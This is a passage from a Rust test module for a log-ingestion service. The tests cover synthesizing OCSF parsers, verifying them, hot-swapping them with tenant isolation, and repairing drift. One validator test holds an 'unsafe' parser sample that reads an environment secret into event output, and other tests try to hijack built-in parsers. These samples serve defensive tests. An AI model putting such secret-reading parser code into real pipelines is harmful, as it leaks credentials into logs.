                    parser_name: "broken_parser_ocsf".to_string(),
                    source_type: "broken_parser".to_string(),
                    vendor_name: "Broken".to_string(),
                    product_name: "Broken".to_string(),
                    ocsf_version: "1.10.0".to_string(),
                    framing: FramingSpec {
                        envelope: EnvelopeKind::None,
                        format: DetectedFormat::Json,
                        regex_templates: Vec::new(),
                    },
                    router: RouterSpec {
                        discriminator_path: None,
                        discriminator_normalize: None,
                        branches: Vec::new(), // Invalid: empty branches fails static + 5-Gate!
                    },
                    golden_samples: Vec::new(),
                })
            })
        }
    }

    /// Mock backend that always synthesizes Network Activity (4001) instead of HTTP (4002),
    /// proving the hard golden-sample regression gate blocks regressed drift repairs!
    struct WrongClassRegressionBackend;

    impl SynthesizerBackend for WrongClassRegressionBackend {
        fn name(&self) -> &str {
            "mock-wrong-class-4001"
        }

        fn synthesize<'life0, 'life1, 'life2, 'async_trait>(
            &'life0 self,
            _req: &'life1 SynthesisRequest<'life2>,
        ) -> Pin<Box<dyn Future<Output = Result<OcsfParserIr>> + Send + 'async_trait>>
        where
            'life0: 'async_trait,
            'life1: 'async_trait,
            'life2: 'async_trait,
            Self: 'async_trait,
        {
            Box::pin(async move {
                Ok(OcsfParserIr {
                    parser_name: "acme_edge_ocsf".to_string(),
                    source_type: "acme_edge".to_string(),
                    vendor_name: "Acme".to_string(),
                    product_name: "Edge".to_string(),
                    ocsf_version: "1.10.0".to_string(),
                    framing: FramingSpec {
                        envelope: EnvelopeKind::None,
                        format: DetectedFormat::Json,
                        regex_templates: Vec::new(),
                    },
                    router: RouterSpec {
                        discriminator_path: None,
                        discriminator_normalize: None,
                        branches: vec![BranchSpec {
                            name: "default".to_string(),
                            match_values: Vec::new(),
                            match_conditions: Vec::new(),
                            class_uid: 4001, // Regression: historical goldens expect 4002!
                            class_name: "Network Activity".to_string(),
                            category_uid: 4,
                            category_name: "Network Activity".to_string(),
                            activity: ActivityRule::Constant {
                                activity_id: 6,
                                activity_name: "Traffic".to_string(),
                            },
                            time: Some(TransformOp::ParseTimestamp {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["timestamp".to_string()],
                                }),
                                format_hint: None,
                            }),
                            status: None,
                            severity_source: None,
                            bindings: vec![FieldBinding {
                                target_path: "src_endpoint.ip".to_string(),
                                transform: TransformOp::IpGuard {
                                    input: Box::new(TransformOp::Path {
                                        segments: vec!["client_ip".to_string()],
                                    }),
                                },
                                omit_if_empty: true,
                            }],
                            explicit_profiles: Vec::new(),
                        }],
                    },
                    golden_samples: Vec::new(),
                })
            })
        }
    }

    #[tokio::test]
    async fn unknown_http_and_process_feeds_quarantine_then_forge_and_hotswap_to_ocsf_1_10() {
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let ingest_ms = 1_787_083_500_000i64;

        // 1. Unknown HTTP feed lands in Base Event quarantine (class_uid = 0)
        let http_samples = unknown_http_samples();
        let mut http_fp = String::new();
        for s in &http_samples {
            let rec = reg.parse_raw_for_tenant("tenant-1", None, s, ingest_ms, 0);
            assert_eq!(rec.class_uid, 0);
            http_fp = rec.payload["unmapped"]["_fingerprint"]
                .as_str()
                .unwrap()
                .to_string();
        }
        assert!(reg.quarantine().get_scoped("tenant-1", 0, &http_fp).is_some());

        // Promote via ocsf-forge 5-Gate bridge!
        let http_res = bridge
            .forge_and_hotswap_for_tenant_with_hint(
                &reg,
                "tenant-1",
                &http_fp,
                Some("acme_edge_http"),
                &http_samples,
                Some(&auto_dir),
            )
            .await
            .expect("http forge_and_hotswap succeeds");

        assert!(http_res.promoted, "5-Gate passed and promoted: {http_res:?}");
        assert!(http_res.verification.passed);
        assert_eq!(http_res.ocsf_version, "1.10.0");
        assert!(http_res.generation.unwrap() >= 1);
        assert!(http_res.persisted_path.is_some());
        assert!(auto_dir
            .join("tenant-1")
            .join(&http_res.parser_name)
            .join("parser.yaml")
            .is_file());
        assert!(auto_dir
            .join("tenant-1")
            .join(&http_res.parser_name)
            .join("forge_meta.json")
            .is_file());
        assert!(reg.quarantine().get_scoped("tenant-1", 0, &http_fp).is_none());

        // Subsequent unhinted event parses cleanly to canonical HTTP Activity (4002) OCSF 1.10.0!
        let next_http = r#"{"acme_edge_ver":"9.2","timestamp":"2026-11-20T14:01:00Z","client_ip":"10.44.9.9","method":"POST","host":"pay.acme-corp.example","path":"/v1/charge","full_url":"https://pay.acme-corp.example/v1/charge","status_code":201,"user_agent":"AcmeSDK/2.1","bytes_out":777}"#;
        let parsed_http = reg.parse_raw_for_tenant("tenant-1", None, next_http, ingest_ms + 5000, 0);
        assert_eq!(parsed_http.class_uid, 4002);
        assert_eq!(parsed_http.ocsf_version, OcsfVersion::V1_10);
        assert_eq!(parsed_http.payload["metadata"]["version"], "1.10.0");

        // 2. Unknown Process EDR feed -> quarantine -> forge -> canonical Process Activity (1007)!
        let proc_samples = unknown_process_samples();
        let mut proc_fp = String::new();
        for s in &proc_samples {
            let rec = reg.parse_raw_for_tenant("tenant-1", None, s, ingest_ms, 0);
            assert_eq!(rec.class_uid, 0);
            proc_fp = rec.payload["unmapped"]["_fingerprint"]
                .as_str()
                .unwrap()
                .to_string();
        }
        let proc_res = bridge
            .forge_and_hotswap_for_tenant_with_hint(
                &reg,
                "tenant-1",
                &proc_fp,
                Some("custom_edr_v4"),
                &proc_samples,
                Some(&auto_dir),
            )
            .await
            .expect("process forge_and_hotswap succeeds");
        assert!(proc_res.promoted, "process 5-Gate passed: {proc_res:?}");
        assert_eq!(proc_res.ocsf_version, "1.10.0");

        let parsed_proc =
            reg.parse_raw_for_tenant("tenant-1", None, &proc_samples[0], ingest_ms + 9000, 0);
        assert_eq!(parsed_proc.class_uid, 1007);
        assert_eq!(parsed_proc.ocsf_version, OcsfVersion::V1_10);
        assert_eq!(parsed_proc.payload["metadata"]["version"], "1.10.0");
    }

    #[tokio::test]
    async fn failed_5_gate_synthesis_is_refused_from_hotswap_and_never_persisted() {
        let reg = ParserRegistry::new();
        let gen_before = reg.generation();
        let count_before = reg.parser_count();
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());

        let failing_bridge = ForgeAutoSynthesizer::with_backend(
            ForgeConfig {
                max_rounds: 2,
                ..ForgeConfig::default()
            },
            Arc::new(AlwaysFailingBackend),
        );

        let samples = unknown_http_samples();
        let fp = structural_fingerprint(&samples[0]);
        let res = failing_bridge
            .forge_and_hotswap_for_tenant(&reg, "tenant-x", &fp, &samples, Some(&auto_dir))
            .await
            .expect("returns structured refusal rather than panicking");

        assert!(!res.promoted, "failed 5-Gate MUST be refused from hot-swap");
        assert!(!res.verification.passed);
        assert!(res.generation.is_none());
        assert!(res.persisted_path.is_none());
        assert!(res.rejection_reason.is_some());
        assert!(!res.diagnostics.is_empty());

        // Live registry & disk must remain 100% untouched!
        assert_eq!(reg.generation(), gen_before);
        assert_eq!(reg.parser_count(), count_before);
        assert!(!auto_dir.exists(), "refused parser must NEVER be written to disk");
    }

    #[tokio::test]
    async fn persisted_auto_parsers_reload_cleanly_across_restarts() {
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let samples = unknown_http_samples();
        let fp = structural_fingerprint(&samples[0]);
        let ingest_ms = chrono::Utc::now().timestamp_millis();

        // Process 1: Forge & persist to auto_parsers/
        let parser_name = {
            let reg1 = ParserRegistry::new();
            let bridge1 = ForgeAutoSynthesizer::offline();
            let res = bridge1
                .forge_and_hotswap_for_tenant_with_hint(
                    &reg1,
                    "tenant-restart",
                    &fp,
                    Some("restart_http_gw"),
                    &samples,
                    Some(&auto_dir),
                )
                .await
                .unwrap();
            assert!(res.promoted);
            res.parser_name
        };

        // Ensure atomic write left zero stray .tmp files behind!
        for entry in fs::read_dir(auto_dir.join("tenant-restart").join(&parser_name)).unwrap() {
            let fname = entry.unwrap().file_name().to_string_lossy().into_owned();
            assert!(!fname.ends_with(".tmp"), "stray temp file left on disk: {fname}");
        }

        // Process 2 (fresh restart!): brand new empty ParserRegistry + ForgeAutoSynthesizer
        let reg2 = ParserRegistry::new();
        let bridge2 = ForgeAutoSynthesizer::offline();
        let load_report = bridge2
            .load_persisted_auto_parsers(&reg2, &auto_dir)
            .expect("reload persisted auto_parsers");

        assert_eq!(load_report.total_found, 1);
        assert_eq!(load_report.loaded_ok, 1);
        assert!(load_report.failures.is_empty());
        assert_eq!(load_report.loaded_parsers, vec![parser_name.clone()]);
        assert_eq!(bridge2.list_tracked_parsers().len(), 1);

        // Immediately parses unhinted events for `tenant-restart` to canonical 4002 after restart!
        let rec = reg2.parse_raw_for_tenant("tenant-restart", None, &samples[1], ingest_ms, 0);
        assert_eq!(rec.class_uid, 4002);
        let expected_canonical = parser_name.strip_suffix("_ocsf").unwrap_or(&parser_name);
        assert_eq!(rec.source_type, expected_canonical);
        assert_eq!(
            rec.payload["metadata"]["log_source"].as_str(),
            Some(expected_canonical)
        );

        // Tenant isolation ALSO survives restart: a different tenant does NOT inherit the binding!
        let other = reg2.parse_raw_for_tenant("tenant-other", None, &samples[1], ingest_ms, 0);
        assert_eq!(other.class_uid, 0);
    }

    #[tokio::test]
    async fn tenant_quarantine_and_routing_isolation_strictly_preserved() {
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let samples = unknown_http_samples();
        let ingest_ms = 1_787_083_500_000i64;

        // Both Tenant A and Tenant B ingest identical unknown feed -> both quarantined independently.
        let mut fp = String::new();
        for s in &samples {
            let ra = reg.parse_raw_for_tenant("tenant-alpha", None, s, ingest_ms, 0);
            let rb = reg.parse_raw_for_tenant("tenant-beta", None, s, ingest_ms, 0);
            assert_eq!(ra.class_uid, 0);
            assert_eq!(rb.class_uid, 0);
            fp = ra.payload["unmapped"]["_fingerprint"]
                .as_str()
                .unwrap()
                .to_string();
        }
        assert!(reg.quarantine().get_scoped("tenant-alpha", 0, &fp).is_some());
        assert!(reg.quarantine().get_scoped("tenant-beta", 0, &fp).is_some());

        // Promote forged parser strictly for `tenant-alpha` ONLY!
        let res = bridge
            .forge_and_hotswap_for_tenant_with_hint(
                &reg,
                "tenant-alpha",
                &fp,
                Some("tenant_isolated_proxy"),
                &samples,
                Some(&auto_dir),
            )
            .await
            .unwrap();
        assert!(res.promoted);

        // Tenant A quarantine cleared & future events parse to canonical 4002!
        assert!(reg.quarantine().get_scoped("tenant-alpha", 0, &fp).is_none());
        let after_a =
            reg.parse_raw_for_tenant("tenant-alpha", None, &samples[0], ingest_ms + 1000, 0);
        assert_eq!(after_a.class_uid, 4002);

        // Tenant B quarantine INTACT & future unhinted events remain quarantined (zero leakage)!
        assert!(reg.quarantine().get_scoped("tenant-beta", 0, &fp).is_some());
        let after_b =
            reg.parse_raw_for_tenant("tenant-beta", None, &samples[0], ingest_ms + 1000, 0);
        assert_eq!(after_b.class_uid, 0);
    }

    #[tokio::test]
    async fn drift_detection_triggers_repair_promotes_on_zero_regressions_and_blocks_on_golden_regression() {
        let reg = ParserRegistry::new();
        let policy = DriftPolicy {
            min_events: 8,
            max_fallback_ratio: 0.15,
            max_unmapped_spike_ratio: 0.25,
            min_novel_unmapped_keys: 1,
            min_drift_samples: 1,
            blocked_repair_cooldown_secs: 900,
            min_promote_interval_secs: 0,
        };
        let bridge = ForgeAutoSynthesizer::offline().with_drift_policy(policy.clone());
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let samples = unknown_http_samples();
        let fp = structural_fingerprint(&samples[0]);
        let ingest_ms = chrono::Utc::now().timestamp_millis();

        // 1. Forge & promote v1
        let v1 = bridge
            .forge_and_hotswap_for_tenant_with_hint(
                &reg,
                "tenant-drift",
                &fp,
                Some("acme_edge"),
                &samples,
                Some(&auto_dir),
            )
            .await
            .unwrap();
        assert!(v1.promoted);
        let parser_name = v1.parser_name.clone();
        let v1_gen = v1.generation.unwrap();
        let v1_yaml_on_disk = fs::read_to_string(
            auto_dir
                .join("tenant-drift")
                .join(&parser_name)
                .join("parser.yaml"),
        )
        .unwrap();

        // Feed 25 drifted events carrying novel vendor keys (proving ring buffer caps at 20!)
        for i in 0..25u32 {
            let drifted_line = format!(
                r#"{{"acme_edge_ver":"10.0","timestamp":"2026-11-20T16:00:{i:02}Z","client_ip":"10.44.8.{}","method":"POST","host":"api.acme-corp.example","path":"/v2/ingest","full_url":"https://api.acme-corp.example/v2/ingest","status_code":200,"user_agent":"AcmeSDK/3.0","bytes_out":2048,"waf_rule_id":"WAF-{i}","ja4_fingerprint":"t13d1516h2"}}"#,
                (i % 200) + 1
            );
            let rec = reg.parse_raw_for_tenant(
                "tenant-drift",
                Some(&parser_name),
                &drifted_line,
                ingest_ms + i as i64 * 1000,
                0,
            );
            assert_eq!(rec.class_uid, 4002);
        }

        let snap = reg.drift_snapshot(&parser_name).unwrap();
        assert_eq!(snap.total_events, 25);
        assert_eq!(snap.unmapped_key_spike_events, 25);
        assert_eq!(
            snap.unmapped_key_spike_samples.len(),
            crate::ingest::registry::MAX_DRIFT_SAMPLES,
            "drift sample ring buffer must be strictly bounded at 20"
        );
        assert!(snap.novel_unmapped_keys.contains(&"waf_rule_id".to_string()));
        assert!(snap.novel_unmapped_keys.contains(&"ja4_fingerprint".to_string()));

        // 2. First test HARD GOLDEN REGRESSION BLOCK: use a backend that emits 4001 instead of 4002!
        let regressive_bridge = ForgeAutoSynthesizer::with_backend(
            ForgeConfig {
                max_rounds: 1,
                // The offline pass would find the right class by itself.
                seed_with_offline: false,
                ..ForgeConfig::default()
            },
            Arc::new(WrongClassRegressionBackend),
        )
        .with_drift_policy(policy.clone());
        // With v1's saved rules the draft is merged into them, so a wrong class cannot replace
        // v1's branch: every golden and drifted sample stays 4002.
        let v1_record = bridge.get_tracked_record(&parser_name).unwrap();
        assert!(v1_record.ir.is_some());
        regressive_bridge.register_tracked_parser(v1_record.clone());
        let merged = regressive_bridge
            .repair_and_maybe_promote(
                &reg,
                &v1_record.parser_yaml,
                &snap.unmapped_key_spike_samples,
                "tenant-drift",
                &v1_record.fingerprints,
                Some(&parser_name),
                None,
                false,
            )
            .await
            .unwrap();
        assert!(merged.golden_total >= 1);
        assert_eq!(merged.golden_passed, merged.golden_total);
        let classes = &merged.verification.as_ref().unwrap().class_uid_distribution;
        assert_eq!(classes.keys().copied().collect::<Vec<_>>(), [4002]);

        // A parser without saved rules (hand-written, or from before they were saved) is replaced
        // as a whole: there the golden samples are what stops the wrong class.
        let mut without_rules = v1_record;
        without_rules.ir = None;
        let mut doc: serde_yaml::Mapping =
            serde_yaml::from_str(&without_rules.parser_yaml).unwrap();
        doc.remove("ir");
        without_rules.parser_yaml = serde_yaml::to_string(&doc).unwrap();
        regressive_bridge.register_tracked_parser(without_rules);

        let blocked = regressive_bridge
            .check_and_repair_drift(&reg, &parser_name, Some(&auto_dir))
            .await
            .expect("regression-blocked drift check returns structured diagnostics");

        assert!(blocked.drift_detected);
        assert!(blocked.trigger_reason.is_triggered());
        assert!(blocked.repair_attempted);
        assert!(!blocked.promotion_allowed, "golden regression MUST block promotion: {blocked:?}");
        assert!(!blocked.promoted_v2);
        assert!(blocked.v1_kept_live, "v1 MUST remain live on golden regression");
        assert!(blocked.blocked_reason.is_some());
        assert!(!blocked.regression_errors.is_empty());
        assert!(blocked.golden_total >= 1);
        assert_eq!(blocked.golden_passed, 0);
        // Live registry generation and disk YAML are completely untouched!
        assert_eq!(reg.generation(), v1_gen);
        assert_eq!(
            fs::read_to_string(
                auto_dir
                    .join("tenant-drift")
                    .join(&parser_name)
                    .join("parser.yaml")
            )
            .unwrap(),
            v1_yaml_on_disk
        );
        let tracked_after_block = regressive_bridge.list_tracked_parsers();
        assert!(tracked_after_block[0].last_drift_blocked_reason.is_some());
        assert!(tracked_after_block[0].last_drift_blocked_at_ms.is_some());
        assert!(!tracked_after_block[0].last_drift_regression_errors.is_empty());

        // 2b. Immediate retry on the blocked bridge hits cooldown (skips re-invoking backend!).
        let cooldown_hit = regressive_bridge
            .check_and_repair_drift(&reg, &parser_name, Some(&auto_dir))
            .await
            .expect("cooldown check returns structured outcome");
        assert!(cooldown_hit.drift_detected);
        assert!(
            !cooldown_hit.repair_attempted,
            "blocked-repair cooldown MUST suppress immediate retry"
        );
        assert!(cooldown_hit
            .blocked_reason
            .as_deref()
            .unwrap_or("")
            .contains("cooldown"));

        // 3. Now run clean drift repair with the offline bridge (0 regressions -> promotes v2!)
        let promoted = bridge
            .check_and_repair_drift(&reg, &parser_name, Some(&auto_dir))
            .await
            .expect("clean drift repair succeeds");

        assert!(promoted.drift_detected);
        assert!(promoted.repair_attempted);
        assert!(promoted.promotion_allowed);
        assert!(promoted.promoted_v2, "0 regressions + 5-Gate pass MUST promote v2: {promoted:?}");
        assert!(!promoted.v1_kept_live);
        assert_eq!(promoted.golden_passed, promoted.golden_total);
        assert!(promoted.regression_errors.is_empty());
        assert!(promoted.generation.unwrap() > v1_gen);

        // Fresh v2 drift counters reset cleanly and historical golden still parses to 4002!
        let snap_v2 = reg.drift_snapshot(&parser_name).unwrap();
        assert_eq!(snap_v2.total_events, 0);
        assert_eq!(snap_v2.unmapped_key_spike_samples.len(), 0);
        let after_v2 = reg.parse_raw_for_tenant("tenant-drift", None, &samples[0], ingest_ms, 0);
        assert_eq!(after_v2.class_uid, 4002);
    }

    #[tokio::test]
    async fn live_ingest_http_control_plane_endpoints_profile_synth_validate_repair_and_status() {
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let reg = Arc::new(ParserRegistry::new());
        // Install a built-in (non-auto-forged) parser to test P0-4 built-in collision refusal.
        reg.hot_swap_parser_with_options(
            "aws_cloudtrail_ocsf",
            r#". = { "class_uid": 6003, "time": 0, "raw_data": string!(.message), "metadata": { "version": "1.10.0" } }"#,
            "1.10.0",
            &["aws_cloudtrail".to_string()],
            None,
        )
        .unwrap();

        let ctrl_tok = "forge-internal-secret-token";
        let cfg = IngestServerConfig {
            auto_parsers_dir: Some(auto_dir.clone()),
            forge: Some(Arc::new(ForgeAutoSynthesizer::offline())),
            internal_control_token: Some(ctrl_tok.to_string()),
            ..IngestServerConfig::default()
        };
        let handle = serve_with_config(
            "127.0.0.1:0".parse().unwrap(),
            Arc::clone(&reg),
            None,
            cfg,
        )
        .await
        .expect("bind ingest server");
        let base = handle.base_url();
        let client = reqwest::Client::new();
        let samples = unknown_http_samples();

        // 0. Unauthenticated request -> HTTP 401 Unauthorized (P0-2)
        let unauth = client
            .post(format!("{base}/internal/parsers/forge/profile"))
            .json(&serde_json::json!({ "samples": samples }))
            .send()
            .await
            .unwrap();
        assert_eq!(unauth.status(), reqwest::StatusCode::UNAUTHORIZED);

        // 1. POST /internal/parsers/forge/profile
        let prof: JsonValue = client
            .post(format!("{base}/internal/parsers/forge/profile"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({ "samples": samples }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(prof["ocsf_version"], "1.10.0");
        assert_eq!(prof["profile"]["total_samples"], 3);

        // 2. POST /internal/parsers/forge/synth (promote=true)
        let synth: JsonValue = client
            .post(format!("{base}/internal/parsers/forge/synth"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .header("X-Tenant-Id", "tenant-http")
            .json(&serde_json::json!({
                "samples": samples,
                "source_hint": "http_control_plane",
                "promote": true
            }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(synth["promoted"], true);
        assert_eq!(synth["verification"]["passed"], true);
        let parser_name = synth["parser_name"].as_str().unwrap().to_string();
        let yaml = synth["parser_yaml"].as_str().unwrap().to_string();

        // 2b. POST /internal/parsers/forge/promote (P1-3 + P0-4):
        //     Promote the verified YAML into a second tenant (`tenant-beta`) cleanly!
        let prom_ok: JsonValue = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": yaml,
                "tenant_id": "tenant-beta",
                "fingerprint": "fp-beta-1",
                "source_hint": "http_control_plane",
                "samples": samples
            }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(prom_ok["promoted"], true);
        assert_eq!(prom_ok["tenant_id"], "tenant-beta");

        // Verify disk paths are tenant-namespaced: <auto_dir>/<safe_tenant>/<safe_name>/parser.yaml!
        assert!(auto_dir
            .join(sanitize_tenant_dir("tenant-http").unwrap())
            .join(&parser_name)
            .join(PARSER_YAML_FILENAME)
            .is_file());
        assert!(auto_dir
            .join(sanitize_tenant_dir("tenant-beta").unwrap())
            .join(&parser_name)
            .join(PARSER_YAML_FILENAME)
            .is_file());

        // Attempt to promote an auto-forged parser colliding with built-in `aws_cloudtrail_ocsf` -> 422 refused!
        let colliding_yaml = yaml.replace(&parser_name, "aws_cloudtrail_ocsf");
        let prom_collide = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": colliding_yaml,
                "tenant_id": "tenant-evil",
                "fingerprint": "fp-evil",
                "source_hint": "aws_cloudtrail",
                "samples": samples
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(prom_collide.status(), reqwest::StatusCode::UNPROCESSABLE_ENTITY);
        let prom_collide_body: JsonValue = prom_collide.json().await.unwrap();
        assert_eq!(prom_collide_body["promoted"], false);
        assert!(prom_collide_body["rejection_reason"]
            .as_str()
            .unwrap_or("")
            .contains("built-in"));

        // 3. POST /internal/parsers/forge/validate (valid YAML passes; unsafe VRL fails!)
        let valid_resp: JsonValue = client
            .post(format!("{base}/internal/parsers/forge/validate"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": yaml,
                "samples": samples
            }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(valid_resp["passed"], true);

        let unsafe_yaml = "name: unsafe_ocsf\nocsf_version: '1.10.0'\nparser_vrl: |\n  s = get_env_var!(\"SECRET\")\n  . = { \"class_uid\": 0, \"raw_data\": s }\n";
        let invalid_resp: JsonValue = client
            .post(format!("{base}/internal/parsers/forge/validate"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": unsafe_yaml,
                "samples": samples
            }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(invalid_resp["passed"], false);
        assert_eq!(invalid_resp["verification"]["gate1_compile_ok"], false);

        // 4. POST /internal/parsers/forge/repair (promote=true on drifted HTTP sample)
        let drifted = vec![
            r#"{"acme_edge_ver":"10.1","timestamp":"2026-11-20T16:30:00Z","client_ip":"10.44.7.7","method":"GET","host":"edge.acme-corp.example","path":"/v2/ping","full_url":"https://edge.acme-corp.example/v2/ping","status_code":200,"user_agent":"Probe/1.0","bytes_out":128,"pop_region":"us-east-1"}"#.to_string(),
        ];
        let rep_resp: JsonValue = client
            .post(format!("{base}/internal/parsers/forge/repair"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .header("X-Tenant-Id", "tenant-http")
            .json(&serde_json::json!({
                "parser_name": parser_name,
                "drifted_samples": drifted,
                "promote": true
            }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rep_resp["promoted_v2"], true);
        assert_eq!(rep_resp["promotion_allowed"], true);

        // 5. GET /internal/parsers/forge/status
        let status: JsonValue = client
            .get(format!("{base}/internal/parsers/forge/status"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(status["active_backend"], "deterministic-offline");
        assert_eq!(status["ocsf_version"], "1.10.0");
        assert_eq!(status["auto_forged_parsers"].as_array().unwrap().len(), 2);
        let http_entry = status["auto_forged_parsers"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["tenant_id"] == "tenant-http")
            .expect("tenant-http entry present");
        assert_eq!(http_entry["revision"], 2);
        let beta_entry = status["auto_forged_parsers"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["tenant_id"] == "tenant-beta")
            .expect("tenant-beta entry present");
        assert_eq!(beta_entry["revision"], 1);

        handle.shutdown().await;

        // 6. Test HTTP 422 refusal on failing synthesis when promote=true
        let fail_reg = Arc::new(ParserRegistry::new());
        let fail_handle = serve_with_config(
            "127.0.0.1:0".parse().unwrap(),
            Arc::clone(&fail_reg),
            None,
            IngestServerConfig {
                internal_control_token: Some(ctrl_tok.to_string()),
                forge: Some(Arc::new(ForgeAutoSynthesizer::with_backend(
                    ForgeConfig {
                        max_rounds: 1,
                        ..ForgeConfig::default()
                    },
                    Arc::new(AlwaysFailingBackend),
                ))),
                ..IngestServerConfig::default()
            },
        )
        .await
        .unwrap();
        let fail_resp = client
            .post(format!("{}/internal/parsers/forge/synth", fail_handle.base_url()))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "samples": samples,
                "promote": true
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(fail_resp.status(), reqwest::StatusCode::UNPROCESSABLE_ENTITY);
        let fail_body: JsonValue = fail_resp.json().await.unwrap();
        assert_eq!(fail_body["promoted"], false);
        assert_eq!(fail_reg.parser_count(), 0);
        fail_handle.shutdown().await;
    }

    #[test]
    fn p0_4_auto_forged_parsers_are_strictly_tenant_namespaced_and_cannot_shadow_builtins() {
        let reg = ParserRegistry::new();
        let ingest_ms = 1_787_083_500_000i64;

        // 1. Register a built-in parser `corp_auth_ocsf` with match alias `corp_auth`.
        reg.hot_swap_parser_with_options(
            "corp_auth_ocsf",
            r#". = { "class_uid": 3002, "time": 0, "raw_data": string!(.message), "metadata": { "version": "1.10.0", "log_source": "builtin_corp_auth" } }"#,
            "1.10.0",
            &["corp_auth".to_string()],
            None,
        )
        .unwrap();

        // 2. An auto-forged hot-swap attempting to overwrite `corp_auth_ocsf` or shadow alias `corp_auth` MUST FAIL!
        let hijack_meta = crate::ingest::registry::HotSwapParserMetadata {
            auto_forged: true,
            tenant_scope: Some("tenant-evil".to_string()),
            ..Default::default()
        };
        let vrl_evil = r#". = { "class_uid": 9999, "time": 0, "raw_data": string!(.message) }"#;
        let prog_evil_1 = crate::ingest::registry::compile_vrl(vrl_evil).unwrap();
        assert!(reg
            .try_hot_swap_compiled_parser_with_metadata(
                "corp_auth_ocsf",
                prog_evil_1,
                vrl_evil.len(),
                "1.10.0",
                &[],
                None,
                hijack_meta.clone(),
            )
            .is_err());
        let prog_evil_2 = crate::ingest::registry::compile_vrl(vrl_evil).unwrap();
        assert!(reg
            .try_hot_swap_compiled_parser_with_metadata(
                "evil_alias_ocsf",
                prog_evil_2,
                vrl_evil.len(),
                "1.10.0",
                &["corp_auth".to_string()],
                None,
                hijack_meta,
            )
            .is_err());

        // Built-in parser still produces class_uid=3002 untouched!
        let rec_builtin = reg.parse_raw_for_tenant("tenant-evil", Some("corp_auth"), "hi", ingest_ms, 0);
        assert_eq!(rec_builtin.class_uid, 3002);

        // 3. Two different tenants install auto-forged parsers with the SAME name & match alias:
        //    each tenant MUST resolve ONLY its own parser (zero cross-tenant leakage)!
        let vrl_a = r#". = { "class_uid": 4001, "time": 0, "raw_data": string!(.message), "metadata": { "version": "1.10.0" } }"#;
        let prog_a = crate::ingest::registry::compile_vrl(vrl_a).unwrap();
        reg.try_hot_swap_compiled_parser_with_metadata(
            "custom_app_ocsf",
            prog_a,
            vrl_a.len(),
            "1.10.0",
            &["custom_app".to_string()],
            None,
            crate::ingest::registry::HotSwapParserMetadata {
                auto_forged: true,
                tenant_scope: Some("tenant-a".to_string()),
                ..Default::default()
            },
        )
        .unwrap();
        let vrl_b = r#". = { "class_uid": 4002, "time": 0, "raw_data": string!(.message), "metadata": { "version": "1.10.0" } }"#;
        let prog_b = crate::ingest::registry::compile_vrl(vrl_b).unwrap();
        reg.try_hot_swap_compiled_parser_with_metadata(
            "custom_app_ocsf",
            prog_b,
            vrl_b.len(),
            "1.10.0",
            &["custom_app".to_string()],
            None,
            crate::ingest::registry::HotSwapParserMetadata {
                auto_forged: true,
                tenant_scope: Some("tenant-b".to_string()),
                ..Default::default()
            },
        )
        .unwrap();

        let rec_a = reg.parse_raw_for_tenant("tenant-a", Some("custom_app"), "msg", ingest_ms, 0);
        let rec_b = reg.parse_raw_for_tenant("tenant-b", Some("custom_app"), "msg", ingest_ms, 0);
        let rec_c = reg.parse_raw_for_tenant("tenant-c", Some("custom_app"), "msg", ingest_ms, 0);
        assert_eq!(rec_a.class_uid, 4001);
        assert_eq!(rec_b.class_uid, 4002);
        assert_eq!(
            rec_c.class_uid, 0,
            "tenant-c must NOT execute tenant-a or tenant-b auto-forged parser"
        );
    }

    #[tokio::test]
    async fn reservoir_warmup_500_sliding_window_100m_history_and_builtin_parser_drift_repair() {
        use crate::ingest::registry::DEFAULT_BASELINE_WARMUP_EVENTS;

        // 1. Default warmup is 500 events (reservoir-sampled), still configurable in tests.
        assert_eq!(DEFAULT_BASELINE_WARMUP_EVENTS, 500);

        let tmp = tempfile::tempdir().unwrap();
        let builtin_dir = tmp.path().join("builtin_parsers");
        let parser_dir = builtin_dir.join("acme_proxy");
